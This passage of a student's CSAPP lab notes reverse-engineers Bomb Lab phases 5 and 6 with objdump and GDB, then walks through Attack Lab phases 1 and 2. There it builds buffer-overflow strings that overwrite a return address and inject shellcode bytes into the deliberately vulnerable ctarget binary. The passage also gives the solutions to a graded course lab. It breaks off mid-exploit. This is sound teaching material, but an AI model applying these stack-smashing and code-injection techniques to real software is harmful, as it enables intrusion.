  40106a:	64 48 8b 04 25 28 00 	mov    %fs:0x28,%rax
  401071:	00 00  # nop
  401073:	48 89 44 24 18       	mov    %rax,0x18(%rsp)
  401078:	31 c0                	xor    %eax,%eax
  40107a:	e8 9c 02 00 00       	callq  40131b <string_length>
  40107f:	83 f8 06             	cmp    $0x6,%eax
  401082:	74 4e                	je     4010d2 <phase_5+0x70>
  401084:	e8 b1 03 00 00       	callq  40143a <explode_bomb>
  401089:	eb 47                	jmp    4010d2 <phase_5+0x70>
  40108b:	0f b6 0c 03          	movzbl (%rbx,%rax,1),%ecx
  40108f:	88 0c 24             	mov    %cl,(%rsp)
  401092:	48 8b 14 24          	mov    (%rsp),%rdx
  401096:	83 e2 0f             	and    $0xf,%edx
  401099:	0f b6 92 b0 24 40 00 	movzbl 0x4024b0(%rdx),%edx
  4010a0:	88 54 04 10          	mov    %dl,0x10(%rsp,%rax,1)
  4010a4:	48 83 c0 01          	add    $0x1,%rax
  4010a8:	48 83 f8 06          	cmp    $0x6,%rax
  4010ac:	75 dd                	jne    40108b <phase_5+0x29>
  4010ae:	c6 44 24 16 00       	movb   $0x0,0x16(%rsp)
  4010b3:	be 5e 24 40 00       	mov    $0x40245e,%esi
  4010b8:	48 8d 7c 24 10       	lea    0x10(%rsp),%rdi
  4010bd:	e8 76 02 00 00       	callq  401338 <strings_not_equal>
  4010c2:	85 c0                	test   %eax,%eax
  4010c4:	74 13                	je     4010d9 <phase_5+0x77>
  4010c6:	e8 6f 03 00 00       	callq  40143a <explode_bomb>
  4010cb:	0f 1f 44 00 00       	nopl   0x0(%rax,%rax,1)
  4010d0:	eb 07                	jmp    4010d9 <phase_5+0x77>
  4010d2:	b8 00 00 00 00       	mov    $0x0,%eax
  4010d7:	eb b2                	jmp    40108b <phase_5+0x29>
  4010d9:	48 8b 44 24 18       	mov    0x18(%rsp),%rax
  4010de:	64 48 33 04 25 28 00 	xor    %fs:0x28,%rax
  4010e5:	00 00 
  4010e7:	74 05                	je     4010ee <phase_5+0x8c>
  4010e9:	e8 42 fa ff ff       	callq  400b30 <__stack_chk_fail@plt>
  4010ee:	48 83 c4 20          	add    $0x20,%rsp
  4010f2:	5b                   	pop    %rbx
  4010f3:	c3                   	retq   
```

**Analyses of phase_5** 

1. `%fs:0x28` is used to detect buffer overflow which is caused by malicious hackers. See [stack canary](.\Tutorials\Others\Stack Canary.md).

   Note that `0x20 - 0x18 = 0x8`, but not 2. The following code move `%fs:0x28` to the place just preceded the return value. If a hacker tried to overwrite the return value(conventionally from lower address to higher), he must overwrite `0x18(%rsp)` first. Since the canary value(`%fs:0x28`) is random and changes every time when the program runs, it is difficult to guess and we can detect the overflow caused by a hacker when comparing it with the original content. 

   ```assembly
     # phase_5()
     401063:	48 83 ec 20          	sub    $0x20,%rsp
     401067:	48 89 fb             	mov    %rdi,%rbx
     40106a:	64 48 8b 04 25 28 00 	mov    %fs:0x28,%rax
     401073:	48 89 44 24 18       	mov    %rax,0x18(%rsp)
     # ...
     4010d9:	48 8b 44 24 18       	mov    0x18(%rsp),%rax
     4010de:	64 48 33 04 25 28 00 	xor    %fs:0x28,%rax    # Verify the content.
     4010e7:	74 05                	je     4010ee <phase_5+0x8c>
     4010e9:	e8 42 fa ff ff       	callq  400b30 <__stack_chk_fail@plt>
   ```

   

2. It seems to be an array. 

3. Note that `movzbl (%rbx,%rax,1),%ecx` moves the least significant byte of the value stored at the address of `(%rbx, %rax, 1)`, but not the value of the address. `movzbl` is different from `lea`. The value is as follows.

   ```shell
   (gdb)x/xw ($rbx + $rax*1)
   # I input "abcdef" so the integer is 0x64636261(64 63 62 61). 
   0x6038c0 <input_strings+320>:   0x64636261 
   # N.B.Little endian. Thus, the first byte at `0x6038c0` is 0x61.
   (gdb)x/bx ($rbx + $rax*1) 
   0x6038c0 <input_strings+320>:   0x61 
   # When %rax is 0, examine 6 characters starting from the 
   # address of "($rbx + $rax*1)".
   (gdb)x/6c ($rbx + $rax*1) 
   0x6038c0 <input_strings+320>:   97 'a'  98 'b'  99 'c'  100 'd' 101 'e' 102 'f'
   ```

   As a result, the content in `$ecx` is `0x61` after this instruction; `0x61` represents `a`, `0x62` represents `b` and so forth. Presumably, it will change when I input other characters. 

   ```assembly
   # Segment 3 from phase_5()
   40108b:	0f b6 0c 03          	movzbl (%rbx,%rax,1),%ecx 
   40108f:	88 0c 24             	mov    %cl,(%rsp) # %cl is the lowest byte of %ecx
   401092:	48 8b 14 24          	mov    (%rsp),%rdx
   401096:	83 e2 0f             	and    $0xf,%edx
   ```

   Obviously, `movzbl (%rbx, %rax, 1), %ecx` instructs moving elements of an array input by a user; `%rax` stores its indices.  

   Since I input `abcdef`, the content in `%cl` is `0x61` which is the lowest byte after executing the above instructions. Consequently, `%edx` stores `0x1` after `401096: 83 e2 0f and  $0xf,%edx`.

   

4. (4.1) After instructions in "Segment 3", `movzbl 0x4024b0(%rdx),%edx` of the below instructions moves the byte stored in `0x4024b0 + 0x1` to `%edx`. 

   ```assembly
     401099:	0f b6 92 b0 24 40 00 	movzbl 0x4024b0(%rdx),%edx  
     4010a0:	88 54 04 10          	mov    %dl,0x10(%rsp,%rax,1)
     4010a4:	48 83 c0 01          	add    $0x1,%rax
     4010a8:	48 83 f8 06          	cmp    $0x6,%rax
     4010ac:	75 dd                	jne    40108b <phase_5+0x29>
   ```

   (4.2) The string stored at the address of `0x4024b0` is as follows:

   ```shell
   (gdb) x/s 0x4024b0
   0x4024b0 <array.3449>:  "maduiersnfotvbylSo you think you can stop the bomb with ctrl-c, do you?"
   ```

   (4.3) Apparently, the character at `0x4024b0 + 0x1` is also `a`. Presumably, it is coincidence because the least significant 4 bits of `0x61(a)` is `0x1`. To verify that, I replace 'a' with '2' in my original answer and now it is `2bcdef`.  Let's start.

   ```shell
   # Set a break point at 0x401099
   (gdb)break *0x401099  # Presume the number of this break point is 3.
   # Rerun after updating the answer. 
   # "< psol.txt" can be omitted since I have input before. To let my note more readable
   # I input it again. 
   (gdb)run < psol.txt 
   (gdb)until 3
   ```

   The content in `%edx` is `d` which is exactly the character of `0x4024b0 + 0x2` in `maduiersnfotvbyl...`

   In conclusion, it is evident that the instructions in `phase_5()` selects elements from the string in (4.2) with the **lowest 4 bits of input characters as indices** and moves them to `0x10(%rsp,%rax,1)`(See assembly segment in 4.1). It compares the string stored at `0x10(%rsp)`(when `%rax` stores 0) with the string stored at `$0x40245e`

   ```assembly
     4010b3:	be 5e 24 40 00       mov    $0x40245e,%esi # The string to compare with. 
     4010b8:	48 8d 7c 24 10       lea    0x10(%rsp),%rdi 
     4010bd:	e8 76 02 00 00       callq  401338 <strings_not_equal>
   ```

   The string at `$0x40245e` is as follows:

   ```shell
   (gdb) x/s 0x40245e
   0x40245e:       "flyers"  # Indices of this word are: 9fe567
   ```

   What we need to do is to find the indices of "flyers" in the string in (4.2). They are `9fe567`. It is easy to input numbers less than 10. How can I input "fe"? It is possible to input characters of which the suffix of the hexadecimal number is  `f` or `e`.  

   ```txt
   o : 0x6f
   n : 0x6e
   ```

   The answer is `9on567`. Great !

##### Phase 6 

1. After giving the first glance of the assembly code of `phase_6`, I concluded that the answer are six numbers. Hence, I input `1 2 3 4 5 6` to test. 

   ```assembly
     4010fc:	48 83 ec 50          	sub    $0x50,%rsp
     # %r13 also deference to the first element of the input array. 
     401100:	49 89 e5             	mov    %rsp,%r13
     401103:	48 89 e6             	mov    %rsp,%rsi
     401106:	e8 51 03 00 00       	callq  40145c <read_six_numbers> # Six numbers.
     40110b:	49 89 e6             	mov    %rsp,%r14
   ```
   
   Obviously and conventionally, the first argument is stored on the top of the current stack dereferenced by the stack pointer `%rsp`. To verify that, I enter some commands as follows:
   
      ```shell
   (gdb)x/w $rsp  
   0x7fffffffe0a0: 0x00000001  # It is 1. 
   (gdb)x/w ($rsp + 0x4)
   0x7fffffffe0a4: 0x00000002  # It is 2, of course. 
   # Show 6 numbers starting at (%rsp).
   (gdb)x/6wd $rsp
      ```
   
2. Keep on reading the segment of assembly code following `0x40110b`. 

   ```assembly
     40110b:	49 89 e6             	mov    %rsp,%r14
     40110e:	41 bc 00 00 00 00    	mov    $0x0,%r12d
      # (1) The value in %eax must be less than or equal to 5
      #  after "40111b: sub $0x1,%eax"
     401114:	4c 89 ed             	mov    %r13,%rbp
     401117:	41 8b 45 00          	mov    0x0(%r13),%eax
     40111b:	83 e8 01             	sub    $0x1,%eax
     40111e:	83 f8 05             	cmp    $0x5,%eax
     401121:	76 05                	jbe    401128 <phase_6+0x34>
     401123:	e8 12 03 00 00       	callq  40143a <explode_bomb>
     # %r12d is incremented by 1. 
     401128:	41 83 c4 01          	add    $0x1,%r12d
     # If "%r12d" is NOT equal to 6(or < 6), instructions started at 0x401132 
     # will be executed.
     40112c:	41 83 fc 06          	cmp    $0x6,%r12d
     401130:	74 21                	je     401153 <phase_6+0x5f>
     401132:	44 89 e3             	mov    %r12d,%ebx
     
     # An inner loop starts from here. 
     401135:	48 63 c3             	movslq %ebx,%rax
     401138:	8b 04 84             	mov    (%rsp,%rax,4),%eax
     40113b:	39 45 00             	cmp    %eax,0x0(%rbp)
     40113e:	75 05                	jne    401145 <phase_6+0x51>
     401140:	e8 f5 02 00 00       	callq  40143a <explode_bomb>
     # The value in %ebx is from %r12d, so %r12d is compared with 5 after being added 1. 
     401145:	83 c3 01             	add    $0x1,%ebx
     401148:	83 fb 05             	cmp    $0x5,%ebx
     # The inner loop ends here.
     40114b:	7e e8                	jle    401135 <phase_6+0x41> 
     
     40114d:	49 83 c5 04          	add    $0x4,%r13
     401151:	eb c1                	jmp    401114 <phase_6+0x20>
     401153:	48 8d 74 24 18       	lea    0x18(%rsp),%rsi
   ```
   
    (1) Starting from `0x401114: mov %r13,%rbp` to `0x401121 jbe 401128` , we can infer that any elements in the array must observe the unsigned(`jbe`) inequation `arr[i] - 1 <= 5` or the bomb will be detonated. 
   
    (2) We can deduce that `%r12d` is used as the indices of the input array, 6 numbers, since it is initialised as 0 at `0x40110e` and is compared with 6 at `0x40112c`. If `%r12d` is NOT equal to 6(namely less than 6 since it is incremented by 1 from 0), the program will jump to `0x401153`, or it will execute the following instructions starting from `0x401132`. 
   
   (3) From `0x401132` to `0x40113b`, we can infer that `%r12d` is moved to `%ebx` and then to `%rax` as an index to fetch the element to be compared with the one dereferenced  by `%rbp` ; the content in `%rbp` is moved from `0x 401117: mov  %r13,%rbp`. Note that `%r13` will be incremented by 4 at `0x40114d: $0x4,%r13` next time. 
   
   (4) Let's delve into the instructions from `0x401135` to `0x40114b`. 
   
   It is obvious that these instructions compare the current element to the next one and they should not be equivalent to each other so the bomb won't be detonated. 
   
   N.B. There are 6 distinct numbers or the bomb will detonated. 
   
3. Since these six numbers hasn't detonated the bomb yet, let's keep on debugging. Set a break point at `0x401153`. 

   ```assembly
     # The program jumps here from 0x401130
     # (gdb)break *0x401153 
     401153:	48 8d 74 24 18       	lea    0x18(%rsp),%rsi 
     401158:	4c 89 f0             	mov    %r14,%rax
     40115b:	b9 07 00 00 00       	mov    $0x7,%ecx
     401160:	89 ca                	mov    %ecx,%edx
     # 7 - 1 and then 7 - 2...
     401162:	2b 10                	sub    (%rax),%edx
     401164:	89 10                	mov    %edx,(%rax)
     401166:	48 83 c0 04          	add    $0x4,%rax
     # %rsi stores the address as same as in 0x18(%rsp), See 0x401153.
     # %rax is approaching 0x18(%rsp) by incrementing 0x4 everytime. 
     40116a:	48 39 f0             	cmp    %rsi,%rax
     40116d:	75 f1                	jne    401160 <phase_6+0x6c>
     40116f:	be 00 00 00 00       	mov    $0x0,%esi
   ```

   (1) The content of current stack is as follows before the above instructions are executed. 
   
   ```txt
   0x14(%rsp) 6
   ...
   0x4(%rsp)  2
0x0(%rsp)  1
   ```

   The value of the stack dereferenced by`0x18(%rsp)` is 0.

   (2) As we know, `%r14` stores the same address of `%rsp` so that the first number (1 , namely arr[0] at`(%rsp)` is replaced by `7-1` and then 2 is replaced by `7-2` and so forth after these instructions from `0x401162` to `0x401166` are executed. 

   (3) The address in `%rax`, which is from `%r14`, is incremented by 4 every loop and is compared with `%rsi`, which is load the address form`0x18(%rsp)`.

   (4) Finally, the array becomes `{6, 5, 4, 3, 2, 1}` from `(%rsp)`  up to `0x14(%rsp)`.
   
   ```shell
   (gdb)x/6wd $rsp
   0x7fffffffe0a0: 6       5       4       3
   0x7fffffffe0b0: 2       1
   ```
   
4. Let's keep on analysing the following instructions from `0x40116f` to `0x4011a9`. 

   ```assembly
     40116f:	be 00 00 00 00       	mov    $0x0,%esi
     401174:	eb 21                	jmp    401197 <phase_6+0xa3>
     
     401176:	48 8b 52 08          	mov    0x8(%rdx),%rdx # An indirect move. 
     40117a:	83 c0 01             	add    $0x1,%eax
     #Recall that `cmp` only update condition codes without altering any other registers.
     40117d:	39 c8                	cmp    %ecx,%eax
     40117f:	75 f5                	jne    401176 <phase_6+0x82>
     401181:	eb 05                	jmp    401188 <phase_6+0x94>
     401183:	ba d0 32 60 00       	mov    $0x6032d0,%edx
     401188:	48 89 54 74 20       	mov    %rdx,0x20(%rsp,%rsi,2)
     40118d:	48 83 c6 04          	add    $0x4,%rsi
     401191:	48 83 fe 18          	cmp    $0x18,%rsi
     401195:	74 14                	je     4011ab <phase_6+0xb7>
     401197:	8b 0c 34             	mov    (%rsp,%rsi,1),%ecx
     40119a:	83 f9 01             	cmp    $0x1,%ecx
     40119d:	7e e4                	jle    401183 <phase_6+0x8f>
     40119f:	b8 01 00 00 00       	mov    $0x1,%eax
     4011a4:	ba d0 32 60 00       	mov    $0x6032d0,%edx
     4011a9:	eb cb                	jmp    401176 <phase_6+0x82>
   ```
   
   (1) Note that at `0x401176: mov 0x8(%rdx),%rdx` it is an indirect move. As an illustration, if the content of `%rax ` is `0x6032d0` after executing the instruction at`0x401183 mov $0x6032d0,%edx`, the value of `%edx` is `0x6032d8` for `0x8(%rdx)`. The it moves the content at the address of  `0x6032d8`  to `%rdx`.
   
   ```shell
   (gdb)x/xw 0x6032d0
   0x6032d0 <node1>:       0x0000014c  # 0x14c = 332
   (gdb)x/xw 0x6032d8
   0x6032d8 <node1+8>:     0x006032e0
   ```
   
   Don't add 8 to `0x6032d0` and move it to `%rdx` directly!
   
   (2) Let' track the flow of instructions starting at `0x40116f`. These following instructions follow the sequence of the process rather than the address of memory. 
   
   ```assembly
   #(2.1). Initialise "%esi" with 0 and unditionally jump to "0x401197"
   40116f:	be 00 00 00 00       	mov    $0x0,%esi
   401174:	eb 21                	jmp    401197 <phase_6+0xa3>
   ```
   
   After that, the program executes from `0x401197`.
   
   ```assembly
   # (2.2) Recall that "%rsi(%esi)" is 0 now, therefore, this instruction moves 
   # the ($rsp + 0*1),6, to "%ecx".
   401197:	8b 0c 34             	mov    (%rsp,%rsi,1),%ecx
   # (2.3) compare 6 with 1: 6 - 1. 
   # N.B. Only condtinal codes are updated and no registers are altered by "cmp". 
   # "%ecx" is still 6. 
   40119a:	83 f9 01             	cmp    $0x1,%ecx
   # (2.4) Since 6 is not less than or equal to 1, it won't jump to 0x401183.
   40119d:	7e e4                	jle    401183 <phase_6+0x8f>
   # (2.5) It moves an immidiate 1 to "$eax" and "0x6032d0" to "%edx". 
   40119f:	b8 01 00 00 00       	mov    $0x1,%eax
   4011a4:	ba d0 32 60 00       	mov    $0x6032d0,%edx
   # (2.6) Unconditionally jump to "0x401176".
   4011a9:	eb cb                	jmp    401176 <phase_6+0x82>
   ```
   
   From `0x401176`
   
   ```assembly
   # (2.7) Copy the data at the address of (0x8 + 0x6032d0) to "%rdx". See (2.5).
   # The data is "0x006032e0". 
   401176:	48 8b 52 08          	mov    0x8(%rdx),%rdx # An indirect move. 
   # (2.8) Increment "%eax" by 1. Compare it with "%ecx" which is now 6. When they are
   # equivalent to each other, "%rdx" is 0x603320.
   # Don's add (0x8*5) + 0x6032d0 directly when it increments 1 to 6. The instructions
   # alternates between dereference and arithmetic. 
   40117a:	83 c0 01             	add    $0x1,%eax
   40117d:	39 c8                	cmp    %ecx,%eax
   40117f:	75 f5                	jne    401176 <phase_6+0x82>
   
   401181:	eb 05                	jmp    401188 <phase_6+0x94>
   401183:	ba d0 32 60 00       	mov    $0x6032d0,%edx
   
   401188:	48 89 54 74 20       	mov    %rdx,0x20(%rsp,%rsi,2) # The sacle is 2, not 1.
   40118d:	48 83 c6 04          	add    $0x4,%rsi
   401191:	48 83 fe 18          	cmp    $0x18,%rsi
   401195:	74 14                	je     4011ab <phase_6+0xb7>
   ```
   
   ```shell
   # Examine the content at 0x6032d8
   (gdb)x/wx (0x6032d0 + 0x8)
   0x6032d8 <node1+8>:     0x006032e0
   ```
   
   The state of memory has been as shown in [state of memeory](.\labs\labs_of_CSAPP3e\2_Bomb_Lab\bomb/stack frame of phase 6 of bomb.xlsx) by now. 
   
5. Now comes the hardest part of the phase 6. Let's keep on analysing the following instructions. 

   ```assembly
     # (1) It moves `0x603320`(when the first element is 6) to %rbx.
     4011ab:	48 8b 5c 24 20       	mov    0x20(%rsp),%rbx
     # Note that it is "lea" not "mov" so it copies the address directly to %rax.
     4011b0:	48 8d 44 24 28       	lea    0x28(%rsp),%rax
     # It should not exceed 0x50(%rsp). 
     4011b5:	48 8d 74 24 50       	lea    0x50(%rsp),%rsi
     # (2) Copy 0x603320 to "%rcx".
     4011ba:	48 89 d9             	mov    %rbx,%rcx
     # Indirectly move (%rax), 0x603310, to "%rdx" 
     # and then move it to 0x8(%rcx), which is also an indirect movement. 
     4011bd:	48 8b 10             	mov    (%rax),%rdx
     4011c0:	48 89 51 08          	mov    %rdx,0x8(%rcx)
     
     # Add 0x8 to 0x28(%rsp). It is 0x30(%rsp).
     4011c4:	48 83 c0 08          	add    $0x8,%rax
     4011c8:	48 39 f0             	cmp    %rsi,%rax
     4011cb:	74 05                	je     4011d2 <phase_6+0xde>
     4011cd:	48 89 d1             	mov    %rdx,%rcx
     4011d0:	eb eb                	jmp    4011bd <phase_6+0xc9>
   ```

6. The last part of the instructions. 

   ```assembly
     4011d2:	48 c7 42 08 00 00 00 	movq   $0x0,0x8(%rdx)
     4011da:	bd 05 00 00 00       	mov    $0x5,%ebp
     4011df:	48 8b 43 08          	mov    0x8(%rbx),%rax
     4011e3:	8b 00                	mov    (%rax),%eax
     4011e5:	39 03                	cmp    %eax,(%rbx)
     4011e7:	7d 05                	jge    4011ee <phase_6+0xfa>
     4011e9:	e8 4c 02 00 00       	callq  40143a <explode_bomb>
     4011ee:	48 8b 5b 08          	mov    0x8(%rbx),%rbx
     4011f2:	83 ed 01             	sub    $0x1,%ebp
     4011f5:	75 e8                	jne    4011df <phase_6+0xeb>
     4011f7:	48 83 c4 50          	add    $0x50,%rsp
   ```

   In the final stage, the instruction (`4011c8: cmp %rsi,%rax`) compares `%rsi(477), %rax(443)` which are the second to the last and the last one; whereas, `443-477 = -34` is less than 0, the bomb will be detonated. 

   Thus, I guess that these numbers are increase from `0x6032d0 ` to `0x603320`. Since the array is `{6, 5, 4, 3, 2, 1} ` which corresponds `{332, 168, 924, 691, 477, 443}`, respectively, I should adjust the array to `{3, 4, 5, 6, 1, 2}` which is generated from `7 - {1, 2, 3, 4, 5, 6}(the original input)`. Subsequently, the original array should be adjusted to `{4,3,2,1,6,5}`. Oh! It is such a complicated bomb. 

### 3) Attack Lab

#### Preparation 

**(1) What is the attack lab?**

It includes two programs with vulnerability and we should generate five attacks to exploit their security weakness.

**(2) Prerequisite** 

Read section 3.12 and 3.12.1 of CSAPP 2e as reference material of this lab since I am reading the second edition. (As a matter of fact, it is a lab of CSAPP 3e.)

**(3) Tips**

*General Tips:*

1. Save the `targetk.tar` to a protected directory; use `chmod` to limit the access of this lab from other users. 

2. `./ctarget -i psol.txt`: supply input from a file, rather than from standard input. 

3. Note that it is an little-endian system. 

4. How to generate "raw" input with `hex2raw`?

   1) Write the hexadecimal, such as byte-code instruction like `48 89 c7`  or `30 31 32 33`,  into a text file named `exploit.txt` or others. Note that the hex characters you pass to `hex2raw` should be separated by white space (blanks or newline).
   
   2) Execute `./hex2raw < exploit.txt > exploit_raw.txt`. Then the hexadecimal value will be converted to coordinated strings as in the ASCII table.
   
   3) We can add comment to input file of `./hex2raw` within ` /* comments */ `; Note there are spaces around each `/*`. 
   
   4) We can convert hexadecimal numbers to raw and write it to one end of a pipeline; programs like `./ctarget` can read it from the other end.  
   
   As an illustration,  the following instruction uses a pipeline to input "exploit string" to `./ctarget`.
   
   ```shell
   Unix> ./hex2raw < ctarget12.txt | ./ctarget 
   ```

5. The address incorporated in your attack string should be one of the following destination: 
   - The address for instructions: `touch1`, `touch2` or `touch3`.
   - The address of your injected code.
   - The address of your gadgets from the gadget farm. 
6. Your exploit string should NOT consist of `0x0a` since it represents `\n`  so the `Gets(...)` will assume that you intend to terminate the string. 

*Tips of " Part II: Return-Oriented Programming"*

1. "Gadgets" are followed by the instruction `ret`, namely the `ret` is after them. Byte `0xc3` encodes the `ret` instruction. See "5 Part II: Return-Oriented Programming" of  ["attacklab.pdf".](.\labs\labs_of_CSAPP3e\3_Attack_Lab\attacklab.pdf)

2. An elaboration of the last paragraph of page 9   ["attacklab.pdf".](.\labs\labs_of_CSAPP3e\3_Attack_Lab\attacklab.pdf)

   ```assembly
   0000000000400f15 <setval_210>:
   400f15: c7 07 d4 48 89 c7 movl $0xc78948d4,(%rdi)
   400f1b: c3 retq
   ```

   Although `c7 07 d4 48 89 c7` encodes `movl $0xc78948d4,(%rdi)` and  `d4 48 89 c7` represents the immediate `$0xc78948d4`, the byte sequence starts from `0x400f18` is  `48 89 c7` , which represents `movq %rax, %rdi`. They are followed by `c3` in the next line which encodes `retq`. Subsequently, they form a "gadget". We can exploit the vulnerability of this code by carrying out an attack. 
   
3. Use `gcc -Og ` to compile `farm.c` and then disassemble the object file to look for "gadgets".  

**(4) Errors**

1. When executing `./ctarget` in CentOS 7. The following error occurred: 

   `FAILED: Initialization error: Running on an illegal host [localhost.localdomain]`

   Why does it occur ?

   The reason is that we can not connect the course's specific grading server network, and my local machine is not recognised. 

   *How to solve it ?* 

   Add an option `-q` after the executable file. It is the same with `rtarget`. 

   ```shell
   ./ctarget -q  # -q instructs not to send results to the grading server. 
   ```

   When debugging with `gdb`, we can add the option after `start`
   
   ```shell
   (gdb)start -q  
   # or
   (gdb)run -q
   ```
   
   
   
   See [resolving issues](.\Tutorials\Others\Resolving Issues of CSAPP Labs.md) and [page 4 of "attacklab.pdf".](.\labs\labs_of_CSAPP3e\3_Attack_Lab\attacklab.pdf)

**(5) How to do the attack lab?** 

If we type a long string, the bounds of arrays will be overrun. Whereas, we should not input meaningless strings to cause buffer overflow only, but do something more interesting. 

#### Part I: Code Injection Attacks

##### Phase 1 (Level 1  touch1)

Task of phase 1: To Call `touch1` when `getbuf()` returns instead of returning to the caller: `test()`.

**Tips:** 

> 1. Find the "BUFFER_SIZE".  (maximum 0x28)

***Analyses:*** 

The C code of `test()` in the ["attacklab.pdf".](.\labs\labs_of_CSAPP3e\3_Attack_Lab\attacklab.pdf) is as follows: 

```c
1 void test()
2 {
3 	int val;
4 	val = getbuf();
5 	printf("No exploit. Getbuf returned 0x%x\n", val);
6 }
```

(1) In order to test, I input `abcd` and let the program run to `0x4017af` in `getbuf()`.

```shell
(gdb)
0x00000000004017af      14      in buf. # Gets() is being called. 
(gdb)
Type string:abcd
```

Here is the disassemble code of `test()` and `getbuf()`:

```assembly
0000000000401968 <test>:
  401968:	48 83 ec 08          	sub    $0x8,%rsp
  40196c:	b8 00 00 00 00       	mov    $0x0,%eax
  401971:	e8 32 fe ff ff       	callq  4017a8 <getbuf>
  401976:	89 c2                	mov    %eax,%edx
  401978:	be 88 31 40 00       	mov    $0x403188,%esi
  40197d:	bf 01 00 00 00       	mov    $0x1,%edi
  401982:	b8 00 00 00 00       	mov    $0x0,%eax
  401987:	e8 64 f4 ff ff       	callq  400df0 <__printf_chk@plt>
  40198c:	48 83 c4 08          	add    $0x8,%rsp
  401990:	c3                   	retq   
 
 #.........

00000000004017a8 <getbuf>:
  4017a8:	48 83 ec 28          	sub    $0x28,%rsp
  4017ac:	48 89 e7             	mov    %rsp,%rdi
> 4017af:	e8 8c 02 00 00       	callq  401a40 <Gets>
  4017b4:	b8 01 00 00 00       	mov    $0x1,%eax
  4017b9:	48 83 c4 28          	add    $0x28,%rsp
  4017bd:	c3                   	retq   
```

When the program is running to `0x4017ac`, I examine the content at the address of `($rsp + 0x28) `; it is 

```shell
(gdb)x/x ($rsp + 0x28)  # 0x401976
```

`0x401976` is exactly the address where the instruction follows the call of `getbuf()`; the instruction at `0x4017bd c3 	retq` will return here and it is what we are going to corrupt. 

(2) Since in `getbuf()` the stack pointer `%rsp` is decreased by `0x28` which is 40, I modify my input with 10 lines of `61 62 63 64`  in `exploit_lv1.txt`. 

```txt
  1 61 62 63 64   /* a b c d */
  2 61 62 63 64
  3 61 62 63 64
  4 61 62 63 64
  5 61 62 63 64
  6 61 62 63 64
  7 61 62 63 64
  8 61 62 63 64
  9 61 62 63 64
 10 61 62 63 64
```

Then I check the current stack of `getbuf()`, I find the last byte of the return address has been corrupted by the terminal `00` of my input string. 

```shell
(gdb) x/wx ($rsp + 0x28)
0x5561dca0:     0x00401900	# The original "76" is replaced by 00('\0'). 
```

That indicates my input has already overwrite part of the return address. 

(3) Let's move on. N.B. The starting address of `touch1` is `0x004017c0`. 

```assembly
00000000004017c0 <touch1>:
  4017c0:	48 83 ec 08          	sub    $0x8,%rsp
  4017c4:	c7 05 0e 2d 20 00 01 	movl   $0x1,0x202d0e(%rip)        # 6044dc <vlevel>
# ...
```

Hence, I input the return address of `touch1` in the line of 11. Note the order of bytes is little endian; the bytes should be as follows:

```txt
11 c0 17 40 00   /* the return address of touch1 */
```

(4) Convert the byte sequence in `exploit_lv1.txt` to input string.

```shell
Linux> ./hex2raw < ./part_1/exploit_lv1.txt > ./part_1/exploit_lv2_raw.txt
```

(5) Then run it again.

```shell
(gdb)start -q < ./part_1/exploit_lv1_raw.txt
```

Great! It called `touch1`. 

##### Phase 2 (Level 2 touch2)

**Tips:** 

> 1. The address of the first instruction of `touch2` is `0x4017ec`.
> 2. Conventionally, the first argument of a function is stored in `%rdi`  for x86-64 or `%edi`  for IA32.
> 3. Review how `ret` is executed so that we can know how to transfer control to `touch2` in our exploit code. 

***Analyses***

(1) How can I have injected code called ? 

The first sentence of the introduction said, "Phase 2 involves injecting a small amount of code as part of your exploit string. "  

It seems that I can write some assembly as part of the input string and then replace the return address in `getbuf` with the position of my assembly code. Then in my exploited code, use `ret` to transfer control to `touch2` and pass arguments to it. 

Hence, since my input string is stored in the current stack of `getbuf` and they have addresses, I can overwrite the return address of `getbuf` with the position of my exploit code. 

(2) To test, I only replace the return address in `getbuf` with the position of `touch2` without any injected code.

```txt
  1 61 62 63 64   /* a b c d */
  2 61 62 63 64
  3 61 62 63 64
  4 61 62 63 64
  5 61 62 63 64
  6 61 62 63 64
  7 61 62 63 64
  8 61 62 63 64
  9 61 62 63 64
 10 61 62 63 64
 11 ec 17 40 00   /* the return address of touch2 */
```

2.1) Then I found that my cookie value had been already loaded at `0x6044e4`. 

```assembly
00000000004017ec <touch2>:
  4017ec:	48 83 ec 08          	sub    $0x8,%rsp
  4017f0:	89 fa                	mov    %edi,%edx
  4017f2:	c7 05 e0 2c 20 00 02 	movl   $0x2,0x202ce0(%rip)        # 6044dc <vlevel>
  4017f9:	00 00 00 
> 4017fc:	3b 3d e2 2c 20 00    	cmp    0x202ce2(%rip),%edi        # 6044e4 <cookie>
  401802:	75 20                	jne    401824 <touch2+0x38>
  401804:	be e8 30 40 00       	mov    $0x4030e8,%esi
# ...
```

```shell
(gdb) x /wx 0x6044e4
0x6044e4 <cookie>:      0x59b997fa  # It is exactly the value of that in "cookie.txt". 
```

2.2) Whereas, when the instruction at `0x4017fc` was being executed, I examined the content in `0x202ce2(%rip)` and found it was another: ` 0x2f8a0000`.  I am confused. See 3.5.

```shell
(gdb) x /wx ($rip + 0x202ce2)
0x6044de <vlevel+2>:    0x2f8a0000
```

(3)  The next step is to inject my exploit code as an input string. 

3.1) Convert instructions to byte sequence with `objdump`.

Here is my exploit code. 

```assembly
# Hand-generated assembly for the level 2.
mov  0x59b997fa, %rdi  # Pass my cookie in %rdi  !! The assembly is wrong.
pushq 0x4017ec  # The position of "touch2"  	 !! Immediate operands should be with $.
retq

# The correct code: 
mov  $0x59b997fa, %rdi  # Don't forget to prefix a "$" before immediate operands.
pushq $0x4017ec			# The position of "touch2"
retq
```

Then generate the byte code with the correct assembly code. 

```shell
gcc -c assem_lv2.s
objdump -d assem_lv2.o > assem_lv2.d	
```

```assembly
assem_lv2.o:     file format elf64-x86-64

Disassembly of section .text:

0000000000000000 <.text>:
    0:   48 c7 c7 fa 97 b9 59    mov    $0x59b997fa,%rdi 
    7:   68 ec 17 40 00          pushq  $0x4017ec
    c:   c3                      retq
```

Omit extraneous values and add some comments. 

```assembly
/* The following byte code is wrong due to incorrect assembly code!! I don't delete them to warn me when I review this lab. */
48 8b 3c 25 fa 97 b9    /*  mov  0x59b997fa,%rdi */  
59
ff 34 25 ec 17 40 00    /* pushq  0x4017ec  */
c3                      /* retq */

/* The correct byte code  */
48 c7 c7 fa 97 b9 59    /* mov $0x59b997fa,%rdi  */
68 ec 17 40 00          /* pushq  $0x4017ec */ 
c3                      /* retq */
```

Combine the bytes with the input string and save them as `exploit_lv2.txt `.

```assembly
  1 48 c7 c7 fa		
  2 97 b9 59 68
  3 ec 17 40 00
  4 c3 00 00 00		/* Replace 61,.. with 0s to avoid misbehivour  */
  5 00 00 00 00
  6 00 00 00 00
  7 00 00 00 00
  8 00 00 00 00
  9 00 00 00 00
 10 00 00 00 00
